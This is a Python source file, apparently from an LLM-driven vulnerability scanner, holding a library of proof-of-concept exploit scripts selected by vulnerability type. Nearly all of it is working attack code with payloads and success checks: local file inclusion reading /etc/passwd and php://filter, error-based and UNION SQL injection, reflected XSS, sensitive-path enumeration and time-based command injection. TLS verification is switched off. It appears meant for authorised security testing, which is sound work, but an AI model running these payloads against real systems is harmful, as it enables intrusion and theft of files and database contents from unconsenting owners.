"""
Pre-built PoC scripts for automated vulnerability verification.

Each script runs inside the Docker sandbox (network_mode=none, read-only rootfs).
The sandbox injects ``TARGET_URL`` into the container environment, and the PoC
scripts use it to construct exploit requests.

IMPORTANT: All scripts use **only stdlib** (urllib, os, sys, re, base64, time).
The sandbox image (python:3.10-slim) does NOT have ``requests`` installed, has
network_mode=none (can't pip install), and is read_only.

PoC scripts are keyed by ``vuln_type`` + optional sub-type.  The dispatcher
selects the right script based on the LLM's ``vuln_type`` parameter.
"""

import ssl
import urllib.parse
import urllib.request
from typing import Dict, Optional

# ─────────────────────────────────────────────────────────────────────
# Shared helper (injected into every script via stdlib-only http_get)
# ─────────────────────────────────────────────────────────────────────

_STDLIB_HTTP_HELPER = """
import urllib.request, urllib.parse, ssl, os, sys

_CTX = ssl._create_unverified_context()

def http_get(url, params=None, timeout=15):
    if params:
        qs = urllib.parse.urlencode(params)
        url = url + ("&" if "?" in url else "?") + qs
    req = urllib.request.Request(url, headers={"User-Agent": "PoC-Verifier/1.0"})
    return urllib.request.urlopen(req, timeout=timeout, context=_CTX)
"""

# ─────────────────────────────────────────────────────────────────────
# Individual PoC scripts (self-contained Python source, stdlib only)
# ─────────────────────────────────────────────────────────────────────

POC_LFI_PASSWD = (
    _STDLIB_HTTP_HELPER
    + r'''
TARGET = os.environ.get("TARGET_URL", "")
PAYLOAD = os.environ.get("PAYLOAD", "../../../../etc/passwd")
PARAM  = os.environ.get("PARAM", "page")

if not TARGET:
    print("[-] TARGET_URL not set")
    sys.exit(1)

print(f"[*] LFI read-file PoC: {TARGET} via {PARAM}={PAYLOAD}")

base = TARGET.split("?")[0]
try:
    resp = http_get(base, params={PARAM: PAYLOAD}, timeout=15)
    body = resp.read().decode("utf-8", errors="replace")
    status = resp.getcode()
except Exception as e:
    print(f"[-] Request failed: {e}")
    sys.exit(1)

if status == 200 and ("root:x:" in body or "[extensions]" in body):
    idx = body.find("root:x:") if "root:x:" in body else body.find("[extensions]")
    snippet = body[idx:idx+400].replace("\n","\n    ")
    print(f"[+] LFI CONFIRMED — system file read successful\n    {snippet}")
    sys.exit(0)
else:
    print(f"[-] LFI not confirmed — status={status} len={len(body)}")
    sys.exit(1)
'''
)

POC_LFI_PHP_FILTER = (
    _STDLIB_HTTP_HELPER
    + r'''
import base64

TARGET = os.environ.get("TARGET_URL", "")
PARAM  = os.environ.get("PARAM", "page")
FILE   = os.environ.get("FILE", "/etc/passwd")

if not TARGET:
    print("[-] TARGET_URL not set")
    sys.exit(1)

payload = f"php://filter/convert.base64-encode/resource={FILE}"
base = TARGET.split("?")[0]

print(f"[*] LFI php://filter PoC: {base} via {PARAM}={payload}")

try:
    resp = http_get(base, params={PARAM: payload}, timeout=15)
    body = resp.read().decode("utf-8", errors="replace").strip()
    status = resp.getcode()
except Exception as e:
    print(f"[-] Request failed: {e}")
    sys.exit(1)

# The response body should be pure base64 if the wrapper worked
try:
    decoded = base64.b64decode(body).decode("utf-8", errors="replace")
    if "root:x:" in decoded or "[extensions]" in decoded:
        print(f"[+] LFI php://filter CONFIRMED — decoded {len(decoded)} bytes of system file")
        idx = max(decoded.find("root:x:"), decoded.find("[extensions]"))
        print(f"    {decoded[idx:idx+300]}")
        sys.exit(0)
    else:
        print(f"[-] base64 decode succeeded but no system-file signature found (len={len(decoded)})")
        print(f"    first 200 chars: {decoded[:200]}")
        sys.exit(1)
except Exception:
    # Maybe the response isn't base64 — check raw text
    if "root:x:" in body or "[extensions]" in body:
        print("[+] LFI confirmed via raw response")
        sys.exit(0)
    print(f"[-] base64 decode failed, raw response len={len(body)}")
    sys.exit(1)
'''
)

POC_SQLI_ERROR = (
    _STDLIB_HTTP_HELPER
    + r'''
TARGET = os.environ.get("TARGET_URL", "")
PARAM  = os.environ.get("PARAM", "id")

if not TARGET:
    print("[-] TARGET_URL not set")
    sys.exit(1)

base = TARGET.split("?")[0]

# — normal request —
try:
    resp = http_get(base, params={PARAM: "1"}, timeout=15)
    body1 = resp.read().decode("utf-8", errors="replace")
except Exception as e:
    print(f"[-] Baseline request failed: {e}")
    sys.exit(1)

# — error-inducing payloads —
payloads = ["1'", '1"', "1')", "' OR '1'='1", "1 AND 1=1"]
SQL_ERRORS = [
    "SQL syntax", "mysql_fetch", "MySQL", "ORA-", "PostgreSQL",
    "sqlite", "Microsoft SQL", "Unclosed quotation mark",
    "You have an error in your SQL syntax",
]

for p in payloads:
    try:
        resp = http_get(base, params={PARAM: p}, timeout=15)
        body2 = resp.read().decode("utf-8", errors="replace")
        status = resp.getcode()
    except Exception:
        continue

    diff = abs(len(body1) - len(body2))
    for pattern in SQL_ERRORS:
        if pattern.lower() in body2.lower():
            print(f"[+] SQLi ERROR-BASED CONFIRMED — payload='{p}' matched '{pattern}'")
            sys.exit(0)
    if status == 500 or diff > 200:
        print(f"[+] SQLi likely — payload='{p}' status={status} diff={diff} bytes")
        sys.exit(0)

print("[-] SQLi error-based not confirmed")
sys.exit(1)
'''
)

POC_SQLI_UNION = (
    _STDLIB_HTTP_HELPER
    + r'''
import re

TARGET = os.environ.get("TARGET_URL", "")
PARAM  = os.environ.get("PARAM", "id")

if not TARGET:
    print("[-] TARGET_URL not set")
    sys.exit(1)

base = TARGET.split("?")[0]

payloads = [
    ("1' UNION SELECT 1,2,3,4,5-- -", r"\b[1-5]\b"),
    ("1' UNION SELECT 1,2,3-- -", r"\b[1-3]\b"),
    ("1' UNION SELECT database(),user(),version()-- -", r"[\w.]+@[\w.]+"),
]

for payload, sig in payloads:
    try:
        resp = http_get(base, params={PARAM: payload}, timeout=15)
        body = resp.read().decode("utf-8", errors="replace")
        if resp.getcode() == 200 and len(body) > 50:
            if re.search(sig, body):
                print(f"[+] SQLi UNION SELECT CONFIRMED — payload='{payload[:50]}...'")
                sys.exit(0)
    except Exception:
        continue

print("[-] SQLi UNION SELECT not confirmed")
sys.exit(1)
'''
)

POC_XSS_REFLECTED = (
    _STDLIB_HTTP_HELPER
    + r'''
TARGET = os.environ.get("TARGET_URL", "")
PARAM  = os.environ.get("PARAM", "name")

if not TARGET:
    print("[-] TARGET_URL not set")
    sys.exit(1)

base = TARGET.split("?")[0]

payloads = [
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert(1)>",
    "<svg/onload=alert(1)>",
    "\"><script>alert(1)</script>",
]

for payload in payloads:
    try:
        resp = http_get(base, params={PARAM: payload}, timeout=15)
        body = resp.read().decode("utf-8", errors="replace")
        if payload in body:
            print(f"[+] XSS REFLECTED CONFIRMED — payload reflected: '{payload[:60]}'")
            sys.exit(0)
    except Exception:
        continue

print("[-] XSS reflected not confirmed — no payload reflected in response")
sys.exit(1)
'''
)

POC_DIR_ENUM = (
    _STDLIB_HTTP_HELPER
    + r'''
TARGET = os.environ.get("TARGET_URL", "")

if not TARGET:
    print("[-] TARGET_URL not set")
    sys.exit(1)

base = TARGET.rstrip("/")

paths = [
    "/phpinfo.php", "/robots.txt", "/.git/HEAD", "/README.md",
    "/admin/", "/login", "/wp-admin/", "/.env", "/backup/",
    "/config.php", "/setup.php", "/server-status",
]

found = []
for path in paths:
    try:
        resp = http_get(base + path, timeout=10)
        if resp.getcode() in (200, 301, 302, 403):
            found.append(f"{path} ({resp.getcode()})")
    except Exception:
        pass

if found:
    print(f"[+] Directory enumeration — {len(found)} interesting paths found:")
    for f in found:
        print(f"    {f}")
    sys.exit(0)
else:
    print("[-] No interesting paths found")
    sys.exit(1)
'''
)

POC_COMMAND_INJECTION = (
    _STDLIB_HTTP_HELPER
    + r'''
import time

TARGET = os.environ.get("TARGET_URL", "")
PARAM  = os.environ.get("PARAM", "cmd")

if not TARGET:
    print("[-] TARGET_URL not set")
    sys.exit(1)

base = TARGET.split("?")[0]

# — baseline timing —
try:
    t0 = time.time()
    http_get(base, params={PARAM: "1"}, timeout=15)
    baseline_t = time.time() - t0
except Exception as e:
    print(f"[-] Baseline request failed: {e}")
    sys.exit(1)

# — time-based command injection probes —
probes = [
    "; sleep 3",
    "| sleep 3",
    "` sleep 3`",
    "$(sleep 3)",
    "| timeout /t 3",
]

for cmd in probes:
    try:
        t0 = time.time()
        http_get(base, params={PARAM: cmd}, timeout=15)
        elapsed = time.time() - t0
        if elapsed > 2.5 and elapsed > baseline_t * 2.5:
            print(f"[+] COMMAND INJECTION CONFIRMED — payload='{cmd}' response={elapsed:.1f}s (baseline={baseline_t:.1f}s)")
            sys.exit(0)
    except Exception:
        continue

print(f"[-] Command injection not confirmed (baseline={baseline_t:.1f}s)")
sys.exit(1)
'''
)

POC_CVE_GENERIC = (
    _STDLIB_HTTP_HELPER
    + r'''
TARGET = os.environ.get("TARGET_URL", "")
CVE_ID = os.environ.get("CVE_ID", "")

if not TARGET:
    print("[-] TARGET_URL not set")
    sys.exit(1)

print(f"[*] CVE verification PoC: {CVE_ID} TARGET={TARGET}")

try:
    resp = http_get(TARGET, timeout=10)
    print(f"[*] Target reachable: status={resp.getcode()} server={resp.headers.get('Server','?')}")
    for h in ("Server", "X-Powered-By", "X-AspNet-Version", "Content-Type"):
        if h in resp.headers:
            print(f"    {h}: {resp.headers[h]}")
except Exception as e:
    print(f"[-] Target unreachable: {e}")
    sys.exit(1)

sys.exit(0)
'''
)

# ─────────────────────────────────────────────────────────────────────
# PoC library index
# ─────────────────────────────────────────────────────────────────────

POC_LIBRARY: Dict[str, str] = {
    # LFI variants
    "lfi":                    POC_LFI_PASSWD,
    "lfi_read_file":          POC_LFI_PASSWD,
    "lfi_passwd":             POC_LFI_PASSWD,
    "lfi_php_filter":         POC_LFI_PHP_FILTER,
    "lfi_php_wrapper":        POC_LFI_PHP_FILTER,
    "file_inclusion":         POC_LFI_PASSWD,
    "path_traversal":         POC_LFI_PASSWD,

    # SQLi variants
    "sqli":                   POC_SQLI_ERROR,
    "sqli_error":             POC_SQLI_ERROR,
    "sqli_error_based":       POC_SQLI_ERROR,
    "sqli_union":             POC_SQLI_UNION,
    "sqli_union_select":      POC_SQLI_UNION,
    "sql_injection":          POC_SQLI_ERROR,
    "sql_injection_union":    POC_SQLI_UNION,

    # XSS variants
    "xss":                    POC_XSS_REFLECTED,
    "xss_reflected":          POC_XSS_REFLECTED,
    "xss_stored":             POC_XSS_REFLECTED,
    "cross_site_scripting":   POC_XSS_REFLECTED,

    # Directory / info
    "dir_enum":               POC_DIR_ENUM,
    "directory_listing":      POC_DIR_ENUM,
    "sensitive_files":        POC_DIR_ENUM,

    # Command injection
    "cmd_injection":          POC_COMMAND_INJECTION,
    "command_injection":      POC_COMMAND_INJECTION,
    "os_command_injection":   POC_COMMAND_INJECTION,
    "rce":                    POC_COMMAND_INJECTION,

    # CVE
    "cve":                    POC_CVE_GENERIC,
    "cve_verify":             POC_CVE_GENERIC,
}


def get_poc(vuln_type: str) -> Optional[str]:
    """Return the PoC script for *vuln_type*, or None if not found."""
    key = vuln_type.lower().strip().replace(" ", "_").replace("-", "_")
    if key in POC_LIBRARY:
        return POC_LIBRARY[key]
    # Fuzzy match
    for k, v in POC_LIBRARY.items():
        if k in key or key in k:
            return v
    return None


def list_poc_types() -> list:
    """Return sorted unique PoC type names."""
    return sorted(set(POC_LIBRARY.keys()))
